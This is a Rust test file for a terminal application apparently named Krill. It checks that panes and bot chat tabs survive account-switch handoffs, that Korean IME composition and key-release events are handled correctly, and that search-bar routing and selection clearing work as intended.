/// 거절이 이미 옮겨 간 살아 있는 칸을 닫아서도 안 된다.
#[gpui::test]
fn closed_replacement_is_removed_but_a_late_refusal_keeps_the_rebound_pane(
    cx: &mut TestAppContext,
) {
    use krill_proto::SessionId;
    use krill_proto::usage::{AccountsSnapshot, SessionHandoff};
    let (view, cx) = open(cx, state_path("gone-replacement"));
    cx.simulate_keystrokes("cmd-t");
    let pane = layout_of(&view, cx).active_tab().focused;
    let (original, replacement) = (SessionId(804), SessionId(805));
    let gone = || pane::failure_to_io_error(krill_proto::control::Failure::NoSession);
    let mut snapshot = AccountsSnapshot::default();
    snapshot.details.handoffs.push(SessionHandoff {
        from: original,
        to: Some(replacement),
        account_id: "next".into(),
        error: None,
    });
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, replacement);
            s.live.insert(pane, Live::new(Task::ready(())));
            s.accounts_snapshot = Arc::new(snapshot);
            assert!(matches!(
                s.settled_attempt(pane, Some(original), Err(gone()), cx),
                Next::Retry
            ));
            assert!(s.layout.pane_exists(pane), "late refusal keeps the pane");
            assert!(
                s.gone_sessions.is_empty(),
                "it says nothing about the new session"
            );
            assert!(matches!(
                s.settled_attempt(pane, Some(replacement), Err(gone()), cx),
                Next::Gone
            ));
            assert!(
                !s.layout.pane_exists(pane),
                "closed replacement must not pin"
            );
        });
    });
}

/// A provider account switch must look like the same pane changing profile: the original's end
/// shows no cold screen or error, and the replacement binds into the same focused pane with the
/// last picture still on screen until its first frame.
#[gpui::test]
fn account_switch_keeps_the_same_pane_and_picture(cx: &mut TestAppContext) {
    use krill_proto::SessionId;
    use krill_proto::usage::{AccountsSnapshot, SessionHandoff};
    let (view, cx) = open(cx, state_path("account-switch-in-place"));
    cx.simulate_keystrokes("cmd-t");
    let pane = layout_of(&view, cx).active_tab().focused;
    let (original, replacement) = (SessionId(806), SessionId(807));
    let gone = || pane::failure_to_io_error(krill_proto::control::Failure::NoSession);
    let snapshot = |to| {
        let mut snapshot = AccountsSnapshot::default();
        snapshot.details.supported = true;
        snapshot.details.handoffs.push(SessionHandoff {
            from: original,
            to,
            account_id: "next".into(),
            error: None,
        });
        snapshot
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let fixture = state_path("account-switch-in-place-target");
            s.paths = Some(Paths {
                socket: fixture.join("run/krilld.sock"),
                holder: fixture.join("holder"),
                krilld: fixture.join("daemon"),
            });
            s.link = Link::Up;
            s.layout.set_session(pane, original);
            s.live.insert(pane, Live::new(Task::ready(())));
            let picture = s.live[&pane].pane.shown();
            s.apply_accounts_snapshot(snapshot(None), cx);
            assert!(matches!(
                s.settled_attempt(pane, Some(original), Err(gone()), cx),
                Next::Gone
            ));
            let cold = krill_proto::control::Cold {
                screen: Vec::new(),
                history: Vec::new(),
            };
            assert!(matches!(
                s.settled(pane, Ok(Got::Cold(original, cold)), cx),
                Next::Gone
            ));
            assert_eq!(s.layout.focused(), Some(pane), "the pane stays focused");
            assert!(s.gone_sessions.is_empty(), "the original is not reaped");
            assert!(s.live[&pane].error.is_none(), "no error while switching");
            assert!(
                !s.live[&pane].pane.is_cold(),
                "no cold screen while switching"
            );
            assert!(std::rc::Rc::ptr_eq(&picture, &s.live[&pane].pane.shown()));

            s.apply_accounts_snapshot(snapshot(Some(replacement)), cx);
            assert_eq!(s.layout.session(pane), Some(replacement));
            assert_eq!(s.layout.focused(), Some(pane));
            assert!(
                std::rc::Rc::ptr_eq(&picture, &s.live[&pane].pane.shown()),
                "the last picture stays until the replacement paints"
            );
        });
    });
}

/// Regression: clicking Switch on the stale-account banner (especially in a bot Chat View tab)
/// must NEVER close or lose the tab when the retiring session's PTY delivers `kind::CLOSED`
/// before the next `ListAccounts` poll reports `handoff.to = Some(replacement)`.
/// Tab, pane, chat mode, bot metadata, transcript, and unsent draft must all stay in place.
#[gpui::test]
fn account_switch_closed_frame_keeps_bot_chat_tab_and_draft_in_place(cx: &mut TestAppContext) {
    use krill_proto::SessionId;
    use krill_proto::agent_history::{ChatItem, ChatItemKind, ChatPollSnapshot};
    use krill_proto::bots::{BotId, BotSessionSummary};
    use krill_proto::screen::Msg as _;
    use krill_proto::usage::{AccountsSnapshot, SessionHandoff};

    let (view, cx) = open(cx, state_path("account-switch-closed-frame-bot-chat"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let tab_count_before = layout_of(&view, cx).tabs().len();
    let (original, replacement) = (SessionId(860), SessionId(861));
    let (ours, _peer) = UnixStream::pair().unwrap();
    let closed_frame = krill_proto::screen::Closed {
        seq: krill_proto::screen::Seq(1),
    }
    .encode()
    .unwrap();
    let (closed_kind, closed_body) = ipc::read_frame(&mut &closed_frame[..]).unwrap().unwrap();
    let bot_id = BotId::new("bot-krill").unwrap();

    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let fixture = state_path("account-switch-closed-frame-bot-chat-target");
            s.paths = Some(Paths {
                socket: fixture.join("run/krilld.sock"),
                holder: fixture.join("holder"),
                krilld: fixture.join("daemon"),
            });
            s.link = Link::Up;
            s.layout.set_session(pane, original);
            s.attach_test(pane, original, ours, cx);
            s.set_pane_chat_view(pane, true, cx);

            // Seed bot metadata in sidebar + Shell sidebar_bots.
            s.sidebar.update(cx, |sidebar, cx| {
                sidebar.register_bot_session(
                    krill_app_core::hosts::HostId::Local,
                    original,
                    krill_bots_ui::bots::BotSessionMeta {
                        bot_id: bot_id.clone(),
                        bot_name: "크릴".into(),
                        emoji: None,
                        avatar_color: Some("blue".into()),
                    },
                    cx,
                );
                // Mark pending (as clicking Switch does at t=0 before ListAccounts arrives).
                sidebar.mark_session_account_pending(
                    krill_app_core::hosts::HostId::Local,
                    original,
                    "agy-profile-2".into(),
                    cx,
                );
            });
            s.sidebar_bots.push(krill_bots_ui::bots::SidebarBot {
                host: krill_app_core::hosts::HostId::Local,
                id: bot_id.clone(),
                name: "크릴".into(),
                emoji: None,
                avatar: krill_bots_ui::bots::avatar::Avatar::Initial("크".into()),
                avatar_color: Some("blue".into()),
                description: String::new(),
                slug: "bot-krill".into(),
                paused: false,
                agent_id: "agy".into(),
                permission: krill_proto::agent::Permission::Yolo,
                can_orchestrate_bots: false,
                workspace: None,
                attention: 0,
                items_open: 0,
                items_need_you: 0,
                access_requesters: Vec::new(),
                sessions: vec![BotSessionSummary {
                    session_id: original,
                    bot_id: bot_id.clone(),
                    link_id: None,
                    label: "크릴".into(),
                    working: false,
                    live: true,
                    pid: 1234,
                    created_at_ms: 1,
                    kind: krill_proto::bots::BotSessionKind::Home,
                    last_error: None,
                    last_message: None,
                    last_activity_at_ms: 0,
                    engine_mode: krill_proto::bots::BotEngineMode::Pty,
                    lifecycle: krill_proto::bots::BotSessionLifecycle::Live,
                    active_agent_id: None,
                    staged_agent_id: None,
                }],
                updated_at_ms: 1,
                schedules: Vec::new(),
            });

            // Seed chat transcript and unsent composer draft.
            s.apply_chat_poll(
                original,
                ChatPollSnapshot {
                    agent: "agy".into(),
                    session_id: "conv-bot-1".into(),
                    transcript_path: "/tmp/conv-bot-1.jsonl".into(),
                    bound: true,
                    next_offset: 100,
                    items: vec![ChatItem {
                        kind: ChatItemKind::Assistant,
                        text: "기존 대화 내용입니다".into(),
                        ..Default::default()
                    }],
                    ..Default::default()
                },
            );
            let input =
                s.ensure_chat_input((krill_app_core::hosts::HostId::Local, original), window, cx);
            input.update(cx, |state, cx| {
                state.set_value("아직 보내지 않은 초안", window, cx);
            });

            let picture = s.live[&pane].pane.shown();

            // 1. Retiring session's PTY delivers CLOSED BEFORE any handoff snapshot arrives!
            assert!(!s.on_frame(pane, closed_kind, &closed_body, cx));

            // Tab, pane, picture, chat view, and bot metadata must ALL remain intact in place.
            assert_eq!(s.layout.tabs().len(), tab_count_before);
            assert!(s.layout.pane_exists(pane));
            assert_eq!(s.layout.focused(), Some(pane));
            assert_eq!(s.layout.session(pane), Some(original));
            assert!(s.is_pane_chat_view(pane, cx));
            assert!(!s.live[&pane].pane.is_closed());
            assert!(!s.live[&pane].pane.is_cold());
            assert!(s.live[&pane].pane.awaiting_account_replacement());
            assert!(s.workspace_closing.is_empty());
            assert!(s.gone_sessions.is_empty());
            assert!(std::rc::Rc::ptr_eq(&picture, &s.live[&pane].pane.shown()));

            // 2. Replacement handoff arrives -> rebinds the SAME tab & pane to `replacement`.
            let mut snap = AccountsSnapshot::default();
            snap.details.supported = true;
            snap.details.handoffs.push(SessionHandoff {
                from: original,
                to: Some(replacement),
                account_id: "agy-profile-2".into(),
                error: None,
            });
            s.apply_accounts_snapshot(snap, cx);
            s.sidebar.update(cx, |sidebar, cx| {
                sidebar.finish_session_account_switch(
                    &krill_app_core::hosts::HostId::Local,
                    original,
                    cx,
                );
            });

            assert_eq!(s.layout.tabs().len(), tab_count_before);
            assert_eq!(s.layout.focused(), Some(pane));
            assert_eq!(s.layout.session(pane), Some(replacement));
            assert!(s.is_pane_chat_view(pane, cx));
            assert!(
                s.sidebar
                    .read(cx)
                    .bot_session_meta_on(&krill_app_core::hosts::HostId::Local, replacement)
                    .is_some(),
                "bot sidebar metadata must follow old -> new"
            );
            assert_eq!(s.sidebar_bots[0].sessions[0].session_id, replacement);

            // Draft text and carried-over messages survive with zero blank flash.
            let new_key = (krill_app_core::hosts::HostId::Local, replacement);
            assert_eq!(
                s.chat.inputs[&new_key].0.read(cx).value().as_ref(),
                "아직 보내지 않은 초안"
            );
            assert_eq!(s.chat.logs[&new_key].items.len(), 1);
            assert_eq!(s.chat.logs[&new_key].items[0].text, "기존 대화 내용입니다");
            assert!(s.chat.logs[&new_key].replace_on_next_poll);

            // An unbound poll while the replacement is still booting must NOT flash blank.
            s.apply_chat_poll(
                replacement,
                ChatPollSnapshot {
                    agent: "agy".into(),
                    bound: false,
                    next_offset: 0,
                    items: Vec::new(),
                    ..Default::default()
                },
            );
            assert_eq!(s.chat.logs[&new_key].items.len(), 1);
            assert!(s.chat.logs[&new_key].replace_on_next_poll);

            // First bound poll cleanly replaces carried items with zero duplication.
            s.apply_chat_poll(
                replacement,
                ChatPollSnapshot {
                    agent: "agy".into(),
                    session_id: "conv-bot-1".into(),
                    transcript_path: "/tmp/conv-bot-1-new-profile.jsonl".into(),
                    bound: true,
                    next_offset: 100,
                    items: vec![ChatItem {
                        kind: ChatItemKind::Assistant,
                        text: "기존 대화 내용입니다".into(),
                        ..Default::default()
                    }],
                    ..Default::default()
                },
            );
            assert!(!s.chat.logs[&new_key].replace_on_next_poll);
            assert_eq!(s.chat.logs[&new_key].items.len(), 1);
            assert_eq!(s.chat.logs[&new_key].items[0].text, "기존 대화 내용입니다");
        });
    });
}

/// OWE-615 원인 1: 연속 음절 입력에서 `insertText` 직후 프레임이 와도 이전 확정 글자가 사라지지 않고
/// 새 preedit가 그 다음 칸에 그려진다. 에코(커서 전진)가 오면 낙관적 글자가 지워진다.
#[gpui::test]
fn ime_pending_survives_pre_echo_frame_and_shifts_preedit(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cell, Cursor, Flags, Op, Revision, Seq, encode_update};

    let (view, cx) = open(cx, state_path("ime-pending"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let frame = |s: &mut Shell, ops: Vec<Op>, cx: &mut Context<Shell>| {
        let f = &encode_update(Revision(1), Seq(0), ops).unwrap()[0];
        let (k, b) = ipc::read_frame(&mut &f[..]).unwrap().unwrap();
        assert!(s.on_frame(pane, k, &b, cx));
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            frame(
                s,
                vec![
                    Op::Reset { cols: 20, lines: 2 },
                    Op::Cursor(Cursor {
                        line: 0,
                        column: 0,
                        visible: true,
                    }),
                ],
                cx,
            );
        });
    });
    cx.run_until_parked();
    // "한" 조합 중 다음 자모: insertText("한") → setMarkedText("ㄱ").
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.replace_and_mark_text_in_range(None, "하", None, window, cx);
        });
    });
    cx.simulate_input("한");
    // 에코 전 프레임(커서 그대로)이 와도 확정 대기가 남는다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            frame(
                s,
                vec![Op::Cursor(Cursor {
                    line: 0,
                    column: 0,
                    visible: true,
                })],
                cx,
            );
            s.replace_and_mark_text_in_range(None, "ㄱ", None, window, cx);
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        let s = view.read(cx);
        let l = &s.live[&pane];
        assert_eq!(
            l.ime.pending().map(|p| (p.origin, p.text)),
            Some((krill_term::ime::CellPoint { line: 0, column: 0 }, "한"))
        );
        let o = l.ime.overlay().expect("새 preedit는 확정 글자 다음 칸");
        assert_eq!(o.origin.column, 2);
        assert_eq!(o.text, "ㄱ");
        assert_eq!(
            l.ime.candidate_anchor(0),
            krill_term::ime::CellPoint { line: 0, column: 2 }
        );
    });
    // 에코(커서가 2열로 전진, 화면에 "한" 표시)가 오면 낙관적 글자가 지워진다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            frame(
                s,
                vec![
                    Op::Line {
                        line: 0,
                        cells: vec![
                            Cell {
                                ch: '한',
                                flags: Flags::WIDE,
                                ..Cell::default()
                            },
                            Cell {
                                flags: Flags::SPACER,
                                ..Cell::default()
                            },
                        ],
                    },
                    Op::Cursor(Cursor {
                        line: 0,
                        column: 2,
                        visible: true,
                    }),
                ],
                cx,
            );
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        let s = view.read(cx);
        let l = &s.live[&pane];
        assert_eq!(l.ime.pending(), None, "에코 도착 후 낙관적 글자 삭제");
        let o = l.ime.overlay().expect("preedit는 에코와 무관하게 유지");
        assert_eq!(o.origin.column, 2);
    });
}

/// 에코보다 삭제·이동·전송 키가 먼저 오면 지운 글자를 계속 덧그리지 않는다.
#[gpui::test]
fn ime_pending_clears_on_edit_keys_before_echo(cx: &mut TestAppContext) {
    use krill_proto::input::Input;
    use krill_proto::screen::Msg as _;

    let (view, cx) = open(cx, state_path("ime-pending-edit"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.attach_test(pane, SessionId(3), ours, cx));
    });
    cx.run_until_parked();
    for key in [
        "backspace",
        "delete",
        "ctrl-u",
        "cmd-backspace",
        "left",
        "enter",
    ] {
        cx.simulate_input("한");
        cx.update(|_, cx| {
            assert_eq!(view.read(cx).live[&pane].ime.pending().unwrap().text, "한");
        });
        cx.simulate_keystrokes(key);
        cx.update(|_, cx| {
            let l = &view.read(cx).live[&pane];
            assert_eq!(l.ime.pending(), None, "{key} 뒤 잔상 없음");
            assert!(l.ime_expiry.is_none());
        });
        let (kind, body) = ipc::read_frame(&mut theirs).unwrap().unwrap();
        assert_eq!(Input::decode(kind, &body).unwrap().bytes, "한".as_bytes());
        let (kind, body) = ipc::read_frame(&mut theirs).unwrap().unwrap();
        assert!(!Input::decode(kind, &body).unwrap().bytes.is_empty());
    }
}

/// 추가 IPC 프레임이 없어도 만료되며, 이전 타이머가 새 입력을 지우지 않는다.
#[gpui::test]
fn ime_pending_expires_without_output_and_rearms_for_new_input(cx: &mut TestAppContext) {
    use krill_term::ime::PENDING_TTL;

    let (view, cx) = open(cx, state_path("ime-pending-expiry"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.attach_test(pane, SessionId(3), ours, cx));
    });
    cx.run_until_parked();
    cx.simulate_input("한");
    cx.run_until_parked();
    cx.executor().advance_clock(PENDING_TTL / 2);
    cx.simulate_input("글");
    cx.run_until_parked();
    cx.executor().advance_clock(PENDING_TTL / 2);
    cx.run_until_parked();
    cx.update(|_, cx| {
        assert_eq!(
            view.read(cx).live[&pane].ime.pending().unwrap().text,
            "한글"
        );
    });
    cx.executor().advance_clock(PENDING_TTL / 2);
    cx.run_until_parked();
    cx.update(|_, cx| {
        let l = &view.read(cx).live[&pane];
        assert_eq!(l.ime.pending(), None, "출력이 멈춰도 잔상 만료");
        assert!(l.ime_expiry.is_none());
    });
}

/// 숨은 입력 캐럿도 IPC 프레임에서 IME 오버레이·후보창·확정 에코로 전달된다.
#[gpui::test]
fn ime_hidden_caret_frames_follow_prompt_and_confirm_echo(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cursor, Op, Revision, Seq, encode_update};
    use krill_term::ime::CellPoint;

    let (view, cx) = open(cx, state_path("ime-hidden-caret"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let frame = |s: &mut Shell, ops: Vec<Op>, cx: &mut Context<Shell>| {
        let bytes = &encode_update(Revision(1), Seq(0), ops).unwrap()[0];
        let (kind, body) = ipc::read_frame(&mut &bytes[..]).unwrap().unwrap();
        assert!(s.on_frame(pane, kind, &body, cx));
    };
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, SessionId(3), ours, cx);
            frame(
                s,
                vec![
                    Op::Reset { cols: 20, lines: 4 },
                    Op::Cursor(Cursor {
                        line: 0,
                        column: 0,
                        visible: true,
                    }),
                ],
                cx,
            );
            // Claude·pi는 하드웨어 커서를 숨긴 채 입력 칸 좌표를 보낸다.
            frame(
                s,
                vec![Op::Cursor(Cursor {
                    line: 3,
                    column: 2,
                    visible: false,
                })],
                cx,
            );
            s.replace_and_mark_text_in_range(None, "한", None, window, cx);
            let ime = &s.live[&pane].ime;
            let caret = CellPoint { line: 3, column: 2 };
            assert_eq!(ime.overlay().map(|o| o.origin), Some(caret));
            assert_eq!(ime.candidate_anchor(0), caret);
            s.replace_text_in_range(None, "한", window, cx);
            s.replace_and_mark_text_in_range(None, "ㄱ", None, window, cx);
            assert!(s.live[&pane].ime.pending().is_some());
            // 에코로 숨은 커서가 전진하면 확정 글자를 더 이상 덧그리지 않는다.
            frame(
                s,
                vec![Op::Cursor(Cursor {
                    line: 3,
                    column: 4,
                    visible: false,
                })],
                cx,
            );
            let ime = &s.live[&pane].ime;
            assert_eq!(ime.pending(), None);
            assert_eq!(
                ime.overlay().map(|o| o.origin),
                Some(CellPoint { line: 3, column: 4 })
            );
            assert_eq!(ime.candidate_anchor(0), CellPoint { line: 3, column: 4 });
        });
    });
    cx.run_until_parked();
}

/// OWE-615 원인 4: 조합 중 일반 문자 키의 `KeyUp`은 영문 Release 시퀀스가 되므로 보내지 않는다.
#[gpui::test]
fn ime_composing_key_up_sends_no_release(cx: &mut TestAppContext) {
    use std::io::Read as _;

    use krill_proto::screen::Msg as _;
    use krill_proto::term_modes::{Modes, TERM_MODES};

    let (view, cx) = open(cx, state_path("ime-keyup"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(3), ours, cx);
            // report_events + report_all: 문자 키 Release도 시퀀스가 나가는 모드.
            let modes = Modes {
                kitty: 11,
                flags: 0,
            };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane, TERM_MODES, &body, cx));
            s.live.get_mut(&pane).unwrap().ime.set_marked("ㅎ", None);
        });
    });
    cx.run_until_parked();
    // 조합 중 "a" 키 Release: report_all 모드에서도 PTY에 가지 않는다.
    cx.simulate_event(gpui::KeyUpEvent {
        keystroke: gpui::Keystroke::parse("a").unwrap(),
    });
    cx.run_until_parked();
    theirs.set_nonblocking(true).unwrap();
    assert!(
        theirs.read(&mut [0; 64]).is_err(),
        "조합 중 문자 키 Release는 전송 없음"
    );
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert!(s.live[&pane].ime.is_composing(), "조합 유지");
    });
    // 조합이 끝나면 같은 Release는 정상 전송된다.
    cx.simulate_input("ㅎ");
    cx.simulate_event(gpui::KeyUpEvent {
        keystroke: gpui::Keystroke::parse("a").unwrap(),
    });
    cx.run_until_parked();
    theirs.set_nonblocking(false).unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let mut next = || {
        let (k, b) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
        krill_proto::input::Input::decode(k, &b).unwrap().bytes
    };
    // 먼저 IME 확정("ㅎ"의 report-all 형식)이 가고, 그 다음 문자 키 Release가 간다.
    assert_eq!(next(), b"\x1b[12622;1u");
    assert_eq!(next(), b"\x1b[97;1:3u");
}

/// AS-02: 포커스 칸 변경(`change`·`open_session`, `window: None`) 때도 IME 조합을 확정해
/// PTY에 보내고 조합 상태를 비운다. 플랫폼 `discardMarkedText`는 테스트 창이 `AppKit`이
/// 아니라 관측할 수 없어, 확정 바이트·상태로 계약을 고정한다.
#[gpui::test]
fn focus_change_commits_ime_without_window(cx: &mut TestAppContext) {
    use krill_proto::screen::Msg as _;
    use std::os::unix::net::UnixStream;
    let (view, cx) = open(cx, state_path("ime-commit-none"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(7), ours, cx);
            s.live.get_mut(&pane).unwrap().ime.set_marked("가", None);
            // `change()`·`open_session()`과 같은 호출 모양(`window: None`).
            s.commit_ime(pane, None, cx);
        });
    });
    cx.run_until_parked();
    let (k, b) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
    assert_eq!(
        krill_proto::input::Input::decode(k, &b).unwrap().bytes,
        "가".as_bytes()
    );
    cx.update(|_, cx| {
        let s = view.read(cx);
        assert!(!s.live[&pane].ime.is_composing(), "조합 비움");
        assert_eq!(s.ime_discards.get(), 1, "플랫폼 조합도 폐기해야 한다");
    });
}

#[gpui::test]
fn ime_marked_text_snaps_scrollback_to_bottom(cx: &mut TestAppContext) {
    use gpui::EntityInputHandler as _;
    use krill_proto::screen::{Cell, HistoryRows, Msg as _, Op, Revision, Seq, encode_update};
    use std::os::unix::net::UnixStream;

    let (view, cx) = open(cx, state_path("ime-scrollback-snap"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;

    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(9), ours, cx);
            let frame = &encode_update(Revision(1), Seq(1), vec![Op::Reset { cols: 10, lines: 3 }])
                .unwrap()[0];
            let (k, b) = krill_proto::ipc::read_frame(&mut &frame[..])
                .unwrap()
                .unwrap();
            assert!(s.on_frame(pane, k, &b, cx));

            // Request scrollback by scrolling up 3 lines (sets in-flight req = 1),
            // then deliver HistoryRows for req = 1.
            s.live.get_mut(&pane).unwrap().pane.scroll(3);
            let hist = HistoryRows {
                req: 1,
                total: 5,
                pages: 0,
                skip: 0,
                rows: vec![vec![Cell::default(); 10]; 5],
            }
            .encode()
            .unwrap();
            let (hk, hb) = krill_proto::ipc::read_frame(&mut hist.as_slice())
                .unwrap()
                .unwrap();
            assert!(s.on_frame(pane, hk, &hb, cx));
            assert_eq!(s.live[&pane].pane.scroll_offset(), 3);

            // Empty marked text while scrolled up does NOT snap scrollback
            s.replace_and_mark_text_in_range(None, "", None, window, cx);
            assert_eq!(s.live[&pane].pane.scroll_offset(), 3);

            // Non-empty Korean composition snaps scrollback to bottom (0) and clears selection
            s.live.get_mut(&pane).unwrap().selection = Some(Anchored {
                anchor: (0, 0),
                head: (0, 3),
                block: false,
            });
            s.replace_and_mark_text_in_range(None, "한", None, window, cx);
            assert_eq!(s.live[&pane].pane.scroll_offset(), 0);
            assert!(s.live[&pane].ime.is_composing());
            assert!(s.live[&pane].selection.is_none());
        });
    });
}

/// AS-12: 포커스가 셸 밖에 있으면(검색 바 입력 중) keyup이 PTY로 새지 않는다.
#[gpui::test]
fn key_up_without_shell_focus_sends_nothing(cx: &mut TestAppContext) {
    use std::io::Read as _;
    use std::os::unix::net::UnixStream;
    let (view, cx) = open(cx, state_path("keyup-unfocused"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            use krill_proto::term_modes::{Modes, TERM_MODES};
            s.attach_test(pane, krill_proto::SessionId(11), ours, cx);
            // kitty 이벤트 보고 모드: 문자 키 Release도 시퀀스가 나가는 모드.
            let modes = Modes {
                kitty: 11,
                flags: 0,
            };
            let body = postcard::to_stdvec(&modes).unwrap();
            assert!(s.on_frame(pane, TERM_MODES, &body, cx));
        });
    });
    // 검색 바를 열어 포커스를 셸 밖으로 옮긴다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.toggle_search(window, cx));
    });
    cx.run_until_parked();
    cx.simulate_event(gpui::KeyUpEvent {
        keystroke: gpui::Keystroke::parse("enter").unwrap(),
    });
    cx.run_until_parked();
    theirs.set_nonblocking(true).unwrap();
    assert!(
        theirs.read(&mut [0; 64]).is_err(),
        "포커스 없는 keyup은 PTY로 보내지 않는다"
    );
}

#[gpui::test]
fn toggle_search_routes_to_editor_over_open_terminal_bar(cx: &mut TestAppContext) {
    let suffix = format!(
        "{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    );
    let repo_dir = std::env::temp_dir().join(format!("krill-search-editor-{suffix}"));
    std::fs::create_dir_all(&repo_dir).unwrap();
    let code_file = repo_dir.join("target.rs");
    std::fs::write(&code_file, "fn search_target() {}\n").unwrap();

    let (view, cx) = open(cx, state_path("toggle-search-routing"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let term_pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(term_pane, krill_proto::SessionId(21), ours, cx);
        });
    });
    cx.run_until_parked();

    // 1. 터미널 탭에서 검색 바를 연다.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.toggle_search(window, cx));
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("search-bar").is_some());

    // 2. 터미널 검색 바를 연 상태에서 에디터 탭으로 전환하면 검색 바가 숨고,
    // ⌘F는 숨은 터미널 바가 아니라 에디터 내장 검색을 연다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| s.open_file(code_file.clone(), cx));
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("search-bar").is_none(),
        "terminal search bar must not render over an editor tab"
    );

    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.toggle_search(window, cx));
    });
    cx.run_until_parked();
    let editor_active = cx.update(|_, cx| {
        let s = view.read(cx);
        let pane = s.layout.focused().expect("editor pane");
        s.editor_search_active(pane, cx)
    });
    assert!(
        editor_active,
        "Cmd+F on focused editor tab must open editor search even when terminal search exists"
    );
    assert!(cx.debug_bounds("search-bar").is_none());

    std::fs::remove_dir_all(&repo_dir).ok();
}

/// AS-17: 출력으로 선택 자리 글자가 바뀌면 선택을 지우고, 그대로면 유지한다.
#[gpui::test]
fn stale_selection_clears_on_new_output(cx: &mut TestAppContext) {
    use krill_proto::screen::{Cell, Op, Revision, Seq, encode_update};
    use std::os::unix::net::UnixStream;
    let (view, cx) = open(cx, state_path("selection-stale"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let row = |t: &str| {
        t.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect::<Vec<_>>()
    };
    let frame = |ops: Vec<Op>| encode_update(Revision(1), Seq(0), ops).unwrap()[0].clone();
    let select_all_first_line = |s: &mut Shell, cx: &mut gpui::Context<Shell>| {
        let l = s.live.get_mut(&pane).unwrap();
        l.selection = Some(Anchored {
            anchor: (0, 0),
            head: (0, 4),
            block: false,
        });
        l.selecting = true;
        assert!(s.select_end(pane, cx));
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(13), ours, cx);
            let reset = frame(vec![
                Op::Reset { cols: 20, lines: 2 },
                Op::Line {
                    line: 0,
                    cells: row("hello"),
                },
            ]);
            let (k, b) = krill_proto::ipc::read_frame(&mut &reset[..])
                .unwrap()
                .unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
            select_all_first_line(s, cx);
            assert_eq!(
                s.live[&pane].selection_text.as_deref(),
                Some("hello"),
                "드래그 끝 스냅샷"
            );
        });
    });
    // 같은 글자 다시 그리면 유지.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let same = frame(vec![Op::Line {
                line: 0,
                cells: row("hello"),
            }]);
            let (k, b) = krill_proto::ipc::read_frame(&mut &same[..])
                .unwrap()
                .unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
            assert!(s.live[&pane].selection.is_some(), "같은 글자는 유지");
        });
    });
    // 출력이 바뀌면(스크롤·리사이즈·재접속) 지운다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let changed = frame(vec![Op::Line {
                line: 0,
                cells: row("world"),
            }]);
            let (k, b) = krill_proto::ipc::read_frame(&mut &changed[..])
                .unwrap()
                .unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
            assert!(s.live[&pane].selection.is_none(), "바뀐 글자는 지움");
            assert!(s.live[&pane].selection_text.is_none());
        });
    });
}

